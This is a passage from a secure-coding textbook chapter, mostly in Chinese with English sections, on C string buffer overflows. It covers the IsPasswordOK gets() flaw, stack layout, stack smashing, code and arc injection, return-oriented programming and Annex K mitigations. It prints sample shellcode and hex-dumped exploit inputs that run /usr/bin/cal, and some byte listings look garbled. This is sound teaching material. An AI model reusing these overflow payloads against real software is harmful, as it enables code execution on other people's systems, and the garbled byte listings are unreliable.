IsPasswordOK() 函数使用 gets() 函数从输入流（由 stdin 引用）读取字符到 Password 指向的数组中，直到遇到文件结束或读取到换行字符。任何换行字符都会被丢弃，并且空字符会紧跟在读入数组的最后一个字符之后立即写入。<string.h> 中定义的 strcmp() 函数将 Password 指向的字符串与字符串字面量 "goodpass" 进行比较，如果字符串相等则返回整数值 0，如果不相等则返回非零整数值。如果密码为 "goodpass"，IsPasswordOK() 函数返回 true，main() 函数因此授予访问权限。

在程序的第一次运行中（图 2.2），用户输入正确密码并获得访问权限。

![](img/306ff08bf9633cc820247ee762b7c9da_46_0.png)

图 2.2. 正确密码授予用户访问权限。

在第二次运行中（图 2.3），提供了错误密码并拒绝访问。

![](img/306ff08bf9633cc820247ee762b7c9da_46_1.png)

图 2.3. 错误密码拒绝用户访问。

不幸的是，该程序包含一个安全缺陷，允许攻击者绕过密码保护逻辑并获得对程序的访问权限。您能识别出这个缺陷吗？

### 安全缺陷：IsPasswordOK

IsPasswordOK 程序中允许攻击者获得未授权访问的安全缺陷是由对 gets() 的调用引起的。如前所述，gets() 函数从标准输入将字符复制到 Password 中，直到遇到文件结束或读取到换行字符。但是，Password 数组仅有足够容纳 11 个字符的密码和一个尾随空字符的空间。如果输入长度超过 11 个字符，此条件会导致写入 Password 数组边界之外。图 2.4 显示了如果程序尝试将 16 字节的数据复制到 12 字节的数组中会发生什么。

![](img/306ff08bf9633cc820247ee762b7c9da_47_0.png)

允许发生越界写入的条件在软件安全中被称为缓冲区溢出。缓冲区溢出在运行时发生；然而，允许缓冲区溢出发生的条件（在此例中）是无界字符串读取，并且可以在程序编译时识别。在探讨此缓冲区溢出如何构成安全风险之前，我们首先需要了解缓冲区溢出和进程内存组织的一般情况。

`IsPasswordOK` 程序还有另一个问题：它不检查 `gets()` 的返回状态。这违反了 "FIO04-C. 检测并处理输入和输出错误"。当 `gets()` 失败时，`password` 缓冲区的内容是不确定的，随后的 `strcmp()` 调用具有未定义行为。在实际程序中，缓冲区甚至可能包含之前由另一用户输入的正确密码。

### 缓冲区溢出

当数据写入特定数据结构所分配内存的边界之外时，就会发生缓冲区溢出。C 和 C++ 容易发生缓冲区溢出，因为这些语言

- 将字符串定义为以空字符结尾的字符数组
- 不执行隐式边界检查
- 提供不强制执行边界检查的字符串标准库调用

取决于内存位置和溢出大小，缓冲区溢出可能未被发现，但可能会损坏数据、导致行为异常或异常终止程序。

缓冲区溢出令人棘手，因为它们并不总是在软件应用程序的开发和测试期间被发现。并非所有 C 和 C++ 实现都能在编译期间识别可能导致缓冲区溢出的软件缺陷，或在运行时报告越界写入。静态分析工具可以帮助在开发过程中早期发现缓冲区溢出。只要测试数据触发可检测的溢出，就可以使用动态分析工具来发现缓冲区溢出。

并非所有缓冲区溢出都会导致软件漏洞。但是，如果攻击者可以操纵用户控制的输入来利用安全缺陷，缓冲区溢出可能会导致漏洞。例如，存在用于覆盖栈中帧以执行任意代码的知名技术。缓冲区溢出也可以通过覆盖相邻内存中的数据结构，在堆或静态内存区域中被利用。

在研究这些利用如何运作之前，了解进程内存是如何组织和管理的很有用。如果您已经熟悉进程内存组织、执行栈和堆管理，请跳至“栈破坏”部分，第 59 页。

### 进程内存组织

### 进程

加载到内存中并由操作系统管理的程序实例。

进程内存通常组织为代码、数据、堆和栈段，如图 2.5 的列 (a) 所示。




| | (a) Generic | (b) UNIX | (c) Win32 |
|---|---|---|---|
| Start of memory | Code | Text | Reserved by OS |
| | Data | Data | Stack |
| | Heap | BSS | Heap |
| | | Heap | Code |
| | | | Constants |
| | | | Static variables |
| End of memory | Stack | Stack | Uninitialized variables |

Figure 2.5. Process memory organization

The code or text segment includes instructions and read-only data. It can be marked read-only so that modifying memory in the code section results in faults. (Memory can be marked read-only by using memory management hardware in the computer hardware platform that supports that feature or by arranging memory so that writable data is not stored in the same page as read-only data.) The data segment contains initialized data, uninitialized data, static variables, and global variables. The heap is used for dynamically allocating process memory. The stack is a last-in, first-out (LIFO) data structure used to support process execution.

The exact organization of process memory depends on the operating system, compiler, linker, and loader—in other words, on the implementation of the programming language. Columns (b) and (c) show possible process memory organization under UNIX and Win32.

## Stack Management

The stack supports program execution by maintaining automatic process-state data. If the main routine of a program, for example, invokes function a(), which in turn invokes function b(), function b() will eventually return control to function a(), which in turn will return control to the main() function (see Figure 2.6).

![](img/306ff08bf9633cc820247ee762b7c9da_48_0.png)

To return control to the proper location, the sequence of return addresses must be stored. A stack is well suited for maintaining this information because it is a dynamic data structure that can support any level of nesting within memory constraints. When a subroutine is called, the address of the next instruction to execute in the calling routine is pushed onto the stack. When the subroutine returns, this return address is popped from the stack, and program execution jumps to the specified location (see Figure 2.7). The information maintained in the stack reflects the execution state of the process at any given instant.

![](img/306ff08bf9633cc820247ee762b7c9da_49_0.png)

## Figure 2.7. Calling a subroutine

In addition to the return address, the stack is used to store the arguments to the subroutine as well as local (or automatic) variables. Information pushed onto the stack as a result of a function call is called a frame. The address of the current frame is stored in the frame or base pointer register. On x86-32, the extended base pointer (ebp) register is used for this purpose. The frame pointer is used as a fixed point of reference within the stack. When a subroutine is called, the calling routine is also pushed onto the stack so that it can be restored when the subroutine exits.

There are two notations for Intel instructions. Microsoft uses the Intel notation

```
mov eax, 4 # Intel Notation
```

GCC uses the AT&T syntax:

```
mov $4, %eax # AT&T Notation
```

Both of these instructions move the immediate value 4 into the eax register. Example 2.4 shows the x86-32 disassembly of a call to foo(MyInt, MyStrPtr) using the Intel notation.

## Example 2.4. Disassembly Using Intel Notation

Click here to view code image

```
01 void foo(int, char *); // function prototype
02
03 int main(void) {
04   int MyInt=1; // stack variable located at ebp-8
05   char *MyStrPtr="MyString"; // stack var at ebp-4
06   /* ... */
07   foo(MyInt, MyStrPtr); // call foo function
08   mov eax, [ebp-4]
09   push eax # Push 2nd argument on stack
10   mov ecx, [ebp-8] # Push 1st argument on stack
11   push ecx # Push the return address on stack and
12   call foo # jump to that address
13   add esp, 8
14   /* ... */
15 }
```

The invocation consists of three steps:

- 1. The second argument is moved into the eax register and pushed onto the stack (lines 8 and 9). Notice how these mov instructions use the ebp register to reference arguments and local variables on the stack.
- 2. The first argument is moved into the ecx register and pushed onto the stack (lines 10 and 11).
- 3. The call instruction pushes a return address (the address of the instruction following the call instruction) onto the stack and transfers control to the foo() function (line 12).

The instruction pointer (eip) points to the next instruction to be executed. When executing sequential instructions, it is automatically incremented by the size of each instruction, so that the CPU will then execute the next instruction in the sequence. Normally, the eip cannot be modified directly; instead, it must be modified indirectly by instructions such as jump, call, and return.

When control is returned to the return address, the stack pointer is incremented by 8 bytes (line 14). (On x86-32, the stack pointer is named esp. The e prefix stands for “extended” and is used to differentiate the 32-bit stack pointer from the 16-bit stack pointer.) The stack pointer pushes to the top of the stack. The direction in which the stack grows depends on the implementation of the pop and push instructions for that architecture (that is, they either increment or decrement the stack pointer). For many popular architectures, including x86, SPARC, and MIPS processors, the stack grows toward lower memory. On these architectures, incrementing the stack pointer is equivalent to popping the stack.

## foo() Function Prologue

A function prologue contains instructions that are executed by a function upon its invocation. The following is the function prologue for the foo() function:

Click here to view code image

```
void foo(int i, char *name) {
    char LocalChar[24];
    int LocalInt;
    push ebp             # Save the frame pointer.
    mov ebp, esp         # Frame pointer for subroutine is set to the
                         # current stack pointer.
    sub esp, 28          # Allocates space for local variables.
    /* ... ... */
}
```

The push instruction pushes the ebp register containing the pointer to the caller’s stack frame onto the stack. The mov instruction sets the frame pointer for the function (the ebp register) to the current stack pointer. Finally, the function allocates 28 bytes of space on the stack for local variables (24 bytes for LocalChar and 4 bytes for LocalInt).

The stack frame for foo() following execution of the function prologue is shown in Table 2.2. On x86, the stack grows toward low memory.

## Table 2.2. Stack Frame for foo() following Execution of the Function Prologue

| Address | Value | Description | Length |
|---|---|---|---|
| 0x0012FF4C | ? | Last local variable—integer: LocalInt | 4 |
| 0x0012FF50 | ? | First local variable—string: LocalChar | 24 |
| 0x0012FF68 | 0x12FF80 | Calling frame of calling function: main() | 4 |
| 0x0012FF6C | 0x401040 | Return address of calling function: main() | 4 |
| 0x0012FF70 | 1 | First argument: MyInt (int) | 4 |
| 0x0012FF74 | 0x40703C | Second argument: pointer to MyString (char *) | 4 |

## foo() Function Epilogue

A function epilogue contains instructions that are executed by a function to return to the caller. The following is the function epilogue to return from the foo() function:

Click here to view code image

```
/* ... ... */
return;
mov esp, ebp           # Restores the stack pointer.
pop ebp                # Restores the frame pointer.
ret                    # Pops the return address off the stack
                       # and transfers control to that location.
}
```

This return sequence is the mirror image of the function prologue shown earlier. The mov instruction restores the caller’s stack pointer (esp) from the frame pointer (ebp). The pop instruction restores the caller’s frame pointer from the stack. The ret instruction pops the return address in the calling function off the stack and transfers control to that location.

## Stack Smashing





栈粉碎发生在缓冲区溢出覆盖分配给执行栈的内存中的数据时。它可能对程序的可靠性和安全性产生严重后果。栈段中的缓冲区溢出可能允许攻击者修改自动变量的值或执行任意代码。

覆盖自动变量可能导致数据完整性丢失，或者在某些情况下导致安全漏洞（例如，如果包含用户ID或密码的变量被覆盖）。更常见的是，栈段中的缓冲区溢出可能导致攻击者通过覆盖指向控制（最终）转移到的地址的指针来执行任意代码。常见示例是覆盖位于栈上的返回地址。此外，还可以覆盖基于帧或栈的异常处理程序指针、函数指针或控制可能转移到的其他地址。

示例程序IsPasswordOK易受栈粉碎攻击。要了解该程序为何易受攻击，有必要准确了解栈的使用方式。

图2.8说明了程序调用IsPasswordOK()函数之前栈的内容。

![](img/306ff08bf9633cc820247ee762b7c9da_51_0.png)

操作系统（OS）或标准启动序列将main()的返回地址放入栈中。进入时，main()保存旧的传入帧指针，该指针同样来自操作系统或标准启动序列。在调用IsPasswordOK()函数之前，栈包含局部布尔变量PwStatus，该变量存储函数IsPasswordOK()返回的状态，以及调用者的帧指针和返回地址。

在程序执行函数IsPasswordOK()期间，栈包含图2.9所示的信息。

![](img/306ff08bf9633cc820247ee762b7c9da_51_1.png)

### 图2.9. 执行IsPasswordOK()期间栈中的信息

请注意，密码与调用者main()的返回地址一起位于栈上，该返回地址位于用于存储密码的内存之后。同样重要的是要理解，在IsPasswordOK()进行的函数调用期间，栈会发生变化。

程序从IsPasswordOK()函数返回后，栈恢复到其初始状态，如图2.10所示。

```
puts("Enter Password: ");
PwStatus=IsPasswordOK();
if (!PwStatus) {
    puts("Access denied");
    exit(-1);
}
else puts("Access granted");
```

| 内容 |
|---|
| 密码存储空间（12字节） |
| 调用者EBP—帧指针main（4字节） |
| 调用者返回地址—main（4字节） |
| PwStatus存储空间（4字节） |
| 调用者EBP—帧指针OS（4字节） |
| main的返回地址—OS（4字节） |
| ... |

### 图2.10. 栈恢复到初始状态

main()函数执行恢复；执行哪个分支取决于IsPasswordOK()函数返回的值。

## 安全缺陷：IsPasswordOK

如前所述，IsPasswordOK程序存在安全缺陷，因为Password数组边界不当，只能容纳11个字符的密码加上一个尾随空字节。通过输入20个字符的密码"12345678901234567890"，可以轻松演示此缺陷，这会导致程序崩溃，如图2.11所示。

![](img/306ff08bf9633cc820247ee762b7c9da_52_0.png)

### 图2.11. 如果Password数组的字符限制被超出，边界不当的Password数组会导致程序崩溃。

要确定崩溃的原因，有必要了解在12字节栈变量中存储20字符密码的影响。请记住，当用户输入20个字节时，存储字符串所需的内存实际上是21个字节，因为字符串由空终止符字符终止。由于可用于存储密码的空间只有12字节，栈中已经分配用于存储其他信息的9个字节（21 – 12 = 9）将被密码数据覆盖。图2.12显示了当对`gets()`的调用读取20字节密码并溢出分配的缓冲区时导致的损坏程序栈。请注意，调用者的帧指针、返回地址以及用于`pwStatus`变量的部分存储空间都已损坏。

![](img/306ff08bf9633cc820247ee762b7c9da_53_0.png)

### 图2.12. 损坏的程序栈

当发生程序故障时，典型用户通常不会假设存在潜在漏洞。典型用户只想重新启动程序。然而，攻击者会调查以查看编程缺陷是否可以被利用。程序崩溃是因为缓冲区溢出导致返回地址被修改，并且新地址无效，或者该地址处的内存（1）不包含有效的CPU指令；（2）包含有效指令，但CPU寄存器未设置为正确执行该指令；或（3）不可执行。精心构造的输入字符串可以使程序产生意外结果，如图2.13所示。

![](img/306ff08bf9633cc820247ee762b7c9da_53_1.png)

### 图2.13. 精心构造的输入字符串产生的意外结果

图2.14显示了当精心构造的输入字符串的内容溢出分配给`Password`的存储空间时，栈内容如何变化。

| 行 | 语句 |
|---|---|
| 1 | puts("Enter Password "); |
| 2 | PwStatus=IsPasswordOK (); |
| 3 | if (!PwStatus) |
| 4 | puts("Access denied"); |
| 5 | exit(-1); |
| 6 | else puts("Access granted"); |

| 栈 |
|---|
| 密码存储空间（12字节）"123456789012" |
| 调用者EBP—帧指针main（4字节）"3456" |
| 调用者返回地址—main（4字节）"W">"（返回到第6行，原为第3行） |
| PwStatus存储空间（4字节）"\0" |
| 调用者EBP—帧指针OS（4字节） |
| main的返回地址—OS（4字节） |

### 图2.14. 使用构造输入字符串发生缓冲区溢出后的程序栈

输入字符串由一些看起来奇怪的字符组成：j>*!。这些都是可以使用键盘或字符映射输入的字符。每个字符都有对应的十六进制值：j = 0x6A，* = 0xA0，* = 0x2A，* = 0x2A，且! = 0x21。在内存中，这四个字符的序列对应一个4字节地址，该地址覆盖栈上的返回地址，因此IsPasswordOK()函数不是返回到main()中调用后紧随其后的指令，而是将控制权交还给“访问授权”分支，绕过密码验证逻辑并允许未经授权访问系统。这种攻击是一种简单的弧注入攻击。弧注入攻击将在“弧注入”部分中更详细地介绍。

## 代码注入

当由于软件缺陷导致返回地址被覆盖时，它很少指向有效指令。因此，将控制权转移到该地址通常会导致陷阱并导致栈损坏。但是，攻击者可以创建一个特制字符串，其中包含指向攻击者也提供的某些恶意代码的指针。当返回地址被覆盖的函数调用返回时，控制权将转移到此代码。恶意代码以子例程返回时易受攻击程序所具有的权限运行，这就是为什么通常以运行root或其他提升权限的程序为目标的原因。恶意代码可以执行任何可编程的功能，但通常只是在受攻破的机器上打开一个远程shell。出于这个原因，注入的恶意代码被称为shellcode。

任何优秀漏洞利用的压轴戏是恶意参数。恶意参数必须具有以下几个特征：

- 必须被易受攻击的程序作为合法输入接受。
- 该参数连同其他可控输入，必须导致执行易受攻击的代码路径。
- 该参数不得在控制权传递给shellcode之前导致程序异常终止。

IsPasswordOK程序也可以因gets()调用导致的缓冲区溢出而被利用来执行任意代码。gets()函数还有一个有趣的特性，即它从stdin指向的输入流中读取字符，直到遇到文件结束或读取到换行字符。任何换行字符都会被丢弃，并且空字符会立即写入数组中最后读取的字符之后。因此，例如，如果输入从文件重定向，gets()返回的字符串中可能包含嵌入的空字符。需要注意的是，gets()函数在C99中已弃用，并从C11标准中删除（大多数实现可能会继续为兼容性原因提供gets()）。但是，fgets()函数读取的数据也可能包含空字符。此问题在《CERT安全编码标准》[Seacord 2008]“FIO37-C. 不要假设fgets()在成功时返回非空字符串”中有进一步记录。

IsPasswordOK程序使用GCC为Linux编译。恶意参数可以存储在二进制文件中，并通过重定向提供给易受攻击的程序，如下所示：

```
$ ./BufferOverflow < exploit.bin
```

当利用代码注入IsPasswordOK程序时，程序栈将按如下方式被覆盖：

单击此处查看代码图像

```
01 /* buf[12] */
02 00 00 00 00
03 00 00 00 00
04 00 00 00 00
05
06 /* *ebp */
07 00 00 00 00
08
09 /* return address */
10 78 fd ff bf
11
12 /* "/usr/bin/cal" */
13 2f 75 73 72
14 2f 62 69 6e
15 2f 63 61 6c
16
17
18 /* null pointer */
19 74 fd ff bf
20
21 /* NULL */
```





```
22   00 00 00 00
23
24   /* exploit code */
25   b8 0b    /* mov    $0xb, %eax */
26   8d 1c 24 /* lea    (%esp), %ebx */
27   8d 4c 24 f0 /* lea    -0x10(%esp), %ecx */
28   8d 54 24 ec /* mov    -0x14(%esp), %edx */
29   cd 50    /* int    $0x50 */
```

本示例中使用的 lea 指令代表“加载有效地址”。lea 指令计算第二个操作数（源操作数）的有效地址，并将其存储在第一个操作数（目标操作数）中。源操作数是使用处理器的一种寻址方式指定的内存地址（偏移部分）；目标操作数是通用寄存器。利用代码的工作原理如下：

- 1. 第一个 mov 指令用于将 0xB 赋值给 %eax 寄存器。0xB 是 Linux 中 execve() 系统调用的编号。
- 2. execve() 函数调用的三个参数在随后的三条指令中设置（两条 lea 指令和一条 mov 指令）。这些参数的数据位于栈上，就在利用代码之前。
- 3. int $0x50 指令用于调用 execve()，从而导致执行 Linux 日历程序，如图 2.15 所示。

![](img/306ff08bf9633cc820247ee762b7c9da_55_0.png)

## 图 2.15. Linux 日历程序

对 fgets 函数的调用不易发生缓冲区溢出，但对 strcpy() 的调用会，如下面修改后的 IsPasswordOK 程序所示：

单击此处查看代码图像

```
01 char buffer[128];
02
03 _Bool IsPasswordOK(void) {
04     char Password[12];
05
06     fgets(buffer, sizeof(buffer), stdin);
07     if (buffer[ strlen(buffer) - 1] == '\n')
08         buffer[ strlen(buffer) - 1] = 0;
09     strcpy(Password, buffer);
10
11     return 0 == strcmp(Password, "goodpass");
12 }
13
14 int main(void) {
15     _Bool PwStatus;
16
17     puts("Enter password:");
18     PwStatus = IsPasswordOK();
19     if (!PwStatus) {
20         puts("Access denied");
21         exit(-1);
22     }
23     else
24         puts("Access granted");
25 return 0;
26 }
```

因为 `strcpy()` 函数只复制源字符串（存储在 `buffer` 中），`Password` 数组不能包含内部空字符。因此，利用更加困难，因为攻击者必须制造任何所需的空字节。

在此情况下，恶意参数位于二进制文件 `exploit.bin` 中：

单击此处查看代码图像

```
000: 31 32 32 33 34 35 36 37 38 39 30 31 32 33 34 35 36 1234567890123456
010: 37 38 39 30 31 32 33 34 04 fc ff ff 78 ff 78 78 78 78 78901234....xxxx
020: 31 ca 03 a 23 fc ff bf b0 4b bb 27 fc ff bf b9 1f 1-#..........
030: fc ff bf 8b 15 23 fc ff bf cd 80 ff ff ff bf b1 ....#.........
040: 31 31 31 31 2f 75 73 72 2f 62 69 6e 2e 63 61 6c 61 111/usr/bin/cal.
```

可以使用重定向将此恶意参数提供给易受攻击的程序，如下所示：

```
% ./BufferOverflow < exploit.bin
```

`strcpy()` 函数返回后，栈被覆盖，如表 2.3 所示。

| 行 | 地址 | 内容 | 描述 |
|---|---|---|---|
| 1 | 0xbffff9c0~0xbffff9cf | "1234567890123456" | Password 的存储空间（16 字节）和填充 |
| 2 | 0xbffff9d0~0xbffff9db | "789012345678" | 额外填充 |
| 3 | 0xbffff9dc | (0xbffff9e0) | 新返回地址 |
| 4 | 0xbffff9e0 | xor %eax,%eax | 将 eax 设置为 0 |
| 5 | 0xbffff9e2 | mov %eax,0xbffff9ff | 用空指针终止指针数组 |
| 6 | 0xbffff9e7 | mov $0xb,%al | 设置 `execve()` 函数调用的代码 |
| 7 | 0xbffff9e9 | mov $0xbffffa03,%ebx | 将 ebx 设置为指向 `execve()` 的第一个参数 |
| 8 | 0xbffff9ee | mov $0xbffff9fb,%ecx | 将 ecx 设置为指向 `execve()` 的第二个参数 |
| 9 | 0xbffff9f3 | mov 0xbffff9ff,%edx | 将 edx 设置为指向 `execve()` 的第三个参数 |
| 10 | 0xbffff9f9 | int $80 | 调用 `execve()` 系统调用 |
| 11 | 0xbffff9fb | 0xbffff9ff | 传递给新程序的参数字符串数组 |
| 12 | 0xbffff9ff | "1111" | 更改为 0x00000000 以终止指针数组，也用作第三个参数 |
| 13 | 0xbffffa03~0xbffffa0f | "/usr/bin/cal\0" | 要执行的命令 |

利用的工作原理如下：

- 1. 二进制数据的前 16 字节（行 1）填充为密码分配的存储空间。尽管程序只为密码分配了 12 字节，但用于编译程序的 GCC 版本按 16 字节的倍数分配栈数据。
- 2. 接下来的 12 字节二进制数据（行 2）填充编译器创建的额外存储空间，以使栈保持 16 字节边界对齐。编译器只分配 12 字节，因为在调用函数时栈中已经包含了 4 字节的返回地址。
- 3. 返回地址被覆盖（行 3），以便在程序执行函数 `IsPasswordOK()` 中的 return 语句时恢复程序执行（行 4），从而导致执行栈中包含的代码（行 4–10）。
- 4. 创建一个零值并用于以空指针终止参数列表（行 4 和 5），因为此利用发出的系统调用的参数必须包含以空指针终止的字符指针列表。由于利用直到最后一个字节之前不能包含空字符，因此空指针必须由利用代码设置。
- 5. 系统调用设置为 `0xb`，这相当于 Linux 中的 `execve()` 系统调用（行 6）。
- 6. `execve()` 函数调用的三个参数已设置（行 7–9）。
- 7. 这些参数的数据位于行 12 和 13。
- 8. 执行 `execve()` 系统调用，从而导致执行 Linux 日历程序（行 10）。

对代码进行逆向工程可用于确定缓冲区到栈帧中返回地址的精确偏移量，从而找到注入的 shellcode 位置。但是，可以放宽这些要求 [Aleph1996]。例如，可以通过在返回地址的大致区域多次重复返回地址来近似返回地址的位置。假设为 32 位架构，返回地址通常是 4 字节对齐的。即使返回地址有偏移，也只有四种可能性需要测试。shellcode 的位置也可以通过在 shellcode 前加上一系列 `nop` 指令来近似（通常称为 `nop` 滑板）。利用只需跳转到 `nop` 指令字段中的某个位置即可执行 shellcode。

大多数现实世界中的栈溢出攻击都采用这种方式：它们覆盖返回地址以将控制权转移到注入的代码。仅仅更改返回地址以跳转到代码中新位置的利用较少见，部分原因是这些漏洞更难找到（取决于找到可以绕过的程序逻辑），对攻击者也较少有用（只允许访问一个程序，而不是运行任意代码）。

## Arc 注入

在“栈溢出”部分中描述的针对 `IsPasswordOK` 程序的第一个利用，修改了返回地址以更改程序的控制流（在此例中，是为了绕过密码保护逻辑）。_Arc 注入_ 技术（有时称为 _return-into-libc_）涉及将控制权转移到进程内存中已存在的代码。这些利用被称为 Arc 注入，因为它们将新的弧（控制流转移）插入程序的控制流图中，而不是注入新代码。使用此技术可以实现更复杂的攻击，包括在栈上安装现有函数（例如 `system()` 或 `exec()`）的地址，以及相应的参数，这些函数可用于执行本地系统上已存在的命令和其他程序。当返回地址从栈中弹出（由 x86 中的 `ret` 或 `iret` 指令）时，返回指令将控制权转移到攻击者指定的函数。通过调用 `system()` 或 `exec()` 等函数，攻击者可以轻松在受攻击机器上以受攻击程序的权限创建 shell。

更糟糕的是，攻击者可以使用 Arc 注入按顺序调用多个函数，参数也由攻击者提供。攻击者现在可以安装并运行相当于包含链式函数的小程序，增加了这些攻击的严重性。

以下程序易受缓冲区溢出攻击：

![](img/306ff08bf9633cc820247ee762b7c9da_57_0.png)

```
01 #include <string.h>
02
03 int get_buff(char *user_input, size_t size) {
04   char buff[40];
05   memcpy(buff, user_input, size);
06   return 0;
07 }
08
09 int main(void) {
10   /* ... */
11   get_buff(tainted_char_array, tainted_size);
12   /* ... */
13 }
```

`user_input` 中的受污数据使用 `memcpy()` 复制到 `buff` 字符数组。如果 `user_input` 大于 `buff` 缓冲区，则可能发生缓冲区溢出。

攻击者可能出于多种原因更喜欢 Arc 注入而非代码注入。因为 Arc 注入使用目标系统内存中已存在的代码，攻击者只需提供函数和参数的地址即可发动成功攻击。这种攻击的足迹可以显著更小，并可用于利用代码注入技术无法利用的漏洞。由于利用完全由现有代码组成，无法通过基于内存的保护方案（例如将内存段（如栈）设置为不可执行）来防止。还可能恢复原始帧以防止被检测到。

将函数调用链式连接可以实现更强大的攻击。例如，安全意识强的程序员可能会遵循最小权限原则 [Saltzer 1975]，并在不需要时放弃权限。通过将多个函数调用链式连接，利用可以重新获得权限，例如，在调用 `system()` 之前调用 `setuid()`。





## 面向返回编程

面向返回编程利用技术与弧注入类似，但利用代码不是返回到函数，而是返回到后跟返回指令的指令序列。任何此类有用的指令序列都称为小工具。针对x86架构已识别出一组图灵完备的小工具，允许用面向返回语言编写任意程序。使用Solaris libc片段、通用编程语言以及用于构建面向返回利用的编译器开发的一组图灵完备代码小工具库也已开发出来[Buchanan 2008]。因此，人们认为面向返回编程利用技术对其他架构也可能有效，存在假定风险。

面向返回编程语言由一组小工具组成。每个小工具指定要放置在堆栈上的某些值，这些值利用代码段中的一个或多个指令序列。小工具执行明确定义的操作，例如加载、加法或跳转。

面向返回编程由组合将执行所需操作的小工具组成。小工具由返回指令执行，堆栈指针指向小工具的地址。

例如，指令序列

```
pop %ebx; ret
```

形成一个小工具，可用于将常量值加载到ebx寄存器中，如图2.16所示。

![](img/306ff08bf9633cc820247ee762b7c9da_58_0.png)

图2.16. 使用面向返回编程构建的小工具

图2.16左侧显示将常量值$0xdeadbeef复制到ebx寄存器所需的x86-32汇编语言指令，右侧显示等效的小工具。当堆栈指针指向小工具时，CPU执行返回指令。生成的小工具从堆栈中弹出常量，并将执行返回到堆栈上的下一个小工具。

面向返回编程还支持条件分支和无条件分支。在面向返回编程中，堆栈指针取代指令指针来控制执行流程。无条件跳转只需将堆栈指针的值更改为指向新的小工具即可。这可以使用指令序列轻松完成

```
pop %esp; ret
```

图2.17对比了无条件分支的x86-32汇编语言编程和面向返回编程惯用法。

![](img/306ff08bf9633cc820247ee762b7c9da_58_1.png)

图2.17. x86-32汇编语言（左侧）和面向返回编程惯用法中的无条件分支

无条件分支可用于分支到堆栈上较早的小工具，从而导致无限循环。条件迭代可以通过循环外的条件分支来实现。

Hovav Shacham的《骨上无辜之肉的几何》[Shacham 2007]包含关于面向返回编程的更完整教程。虽然面向返回编程可能看起来非常复杂，但这种复杂性可以被编程语言和编译器抽象化，使其成为编写利用代码的可行技术。

### 2.4. 字符串缓解策略

由于字符串操作中的错误长期以来被认为是C和C++中缓冲区溢出的主要来源，因此已制定了许多缓解策略。这些策略包括旨在防止缓冲区溢出发生的策略，以及旨在检测缓冲区溢出并安全恢复而不允许故障被利用的策略。

与其完全依赖某个给定的缓解策略，不如遵循结合多种策略的纵深防御策略通常更有利。一种常见的方法是将安全技术一致地应用于字符串处理（一种预防策略），并辅以一个或多个运行时检测和恢复方案。

### 字符串处理

CERT C安全编码标准[Seacord 2008]，“STR01-C. 采用并实施一致的字符串管理计划”，建议选择一种处理字符串的方法并在整个项目中一致地应用它。否则，决定权将留给单个程序员，他们可能会做出不同且不一致的选择。字符串处理函数可以根据其内存管理方式分类。有三种基本模型：

- 调用者分配，调用者释放（C99, OpenBSD, C11 附录K）
- 被调用者分配，调用者释放（ISO/IEC TR 24731-2）
- 被调用者分配，被调用者释放（C++ std::basic_string）

可以争论第一种模型是否比第二种模型更安全，或者反之亦然。第一种模型更清楚何时需要释放内存，并且更有可能防止泄漏，但第二种模型确保有足够的内存可用（malloc()调用失败时除外）。

第三种内存管理模式（由被调用者同时分配和释放存储）是三种解决方案中最安全的，但仅在C++中可用。

### C11 附录K 边界检查接口

第一种内存管理模式（调用者分配，调用者释放）由<string.h>中定义的C字符串处理函数、OpenBSD函数strcpy()和strcat()以及C11 附录K边界检查接口实现。在调用这些函数之前，内存可以静态或动态分配，使该模式达到最佳效率。C11 附录K提供替代库函数，以促进更安全、更可靠的编程。替代函数验证输出缓冲区是否足够大以容纳预期结果，如果不够大则返回失败指示器。数据永远不会写入数组末尾之后。所有字符串结果都是空终止的。

C11 附录K边界检查接口主要设计为现有函数的更安全替代品。例如，C11 附录K定义了strcpy_s()、strcat_s()、strncpy_s()和strncat_s()函数，分别作为strcpy()、strcat()、strncpy()和strncat()的替代品，适用于源字符串长度未知或保证小于目标缓冲区已知大小的情况。

C11 附录K函数由微软创建，以帮助响应众多广为人知的安全事件，对其现有旧代码库进行改造。这些函数随后被提议给ISO/IEC JTC1/SC22/WG14编程语言C国际标准化工作组进行标准化。这些函数作为ISO/IEC TR 24731-1发布，后来以规范性附录中指定的一组可选扩展形式并入C11。由于C11 附录K函数通常可以作为旧代码中原始库函数的简单替代品，CERT C安全编码标准[Seacord 2008]，“STR07-C. 使用TR 24731修复现有字符串操作代码”，建议在实现该附录的实现中为此目的使用它们。（此类实现预期将定义__STDC_LIB_EXT1__宏。）

附录K还解决了另一个使编写健壮代码复杂化的问题：那些不是可重入的函数，因为它们返回指向函数拥有的静态对象的指针。此类函数可能会带来麻烦，因为如果函数被再次调用（可能由另一个线程调用），之前返回的结果可能会发生变化。

C11 附录K是规范性但可选的附录——你应该确保它在所有目标平台上都可用。尽管这些函数最初由微软开发，但随Microsoft Visual C++ 2012及更早版本提供的边界检查库实现并不完全符合附录K，因为在标准化过程中对这些函数所做的更改未回溯到Microsoft Visual C++。

“字符串复制边界不当”部分中的示例2.1可以使用C11 附录K函数重新实现，如示例2.5所示。该程序与原始示例类似，只是检查了数组边界。如果输入八个或更多字符，则存在实现定义的行为（通常，程序中止）。

### 示例2.5. 使用gets_s()从stdin读取

单击此处查看代码图像

```
01 #define __STDC_WANT_LIB_EXT1__ 1
```



```
02 #include <stdio.h>
03 #include <stdlib.h>
04
05 void get_y_or_n(void) {
06   char response[8];
07   size_t len = sizeof(response);
08   puts("Continue? [y] n: ");
09   gets_s(response, len);
10   if (response[0] == 'n')
11     exit(0);
12 }
```

大多数边界检查函数在检测到错误（例如无效参数或输出缓冲区可用字节不足）时，会调用一个特殊的运行时约束处理程序函数。该函数可能会打印错误消息和/或中止程序。程序员可以通过 `set_constraint_handler_s()` 函数控制调用哪个处理程序函数，并在需要时使处理程序简单地返回。如果处理程序简单地返回，则调用处理程序的函数会使用其返回值向其调用者指示失败。安装了会返回的处理程序的程序必须检查对任何边界检查函数的每次调用的返回值，并适当处理错误。CERT C安全编码标准 [Seacord 2008]，“ERR03-C. 调用由TR24731-1定义的函数时使用运行时约束处理程序”，建议安装运行时约束处理程序以消除实现定义的行为。

使用C11附录K边界检查函数从标准输入读取的示例2.1可以通过牺牲一些额外的复杂性来改进，以消除实现定义的行为，如示例2.6所示。

### 示例 2.6. 使用 gets_s() 从标准输入读取（改进版）

单击此处查看代码图像

```
01 #define __STDC_WANT_LIB_EXT1__ 1
02 #include <stdio.h>
03 #include <stdlib.h>
04
05 void get_y_or_n(void) {
06   char response[8];
07   size_t len = sizeof(response);
08   puts("Continue? [y] n: ");
09   if ((gets_s(response, len) == NULL) || (response[0] == 'n')) {
10     exit(0);
11   }
12 }
13
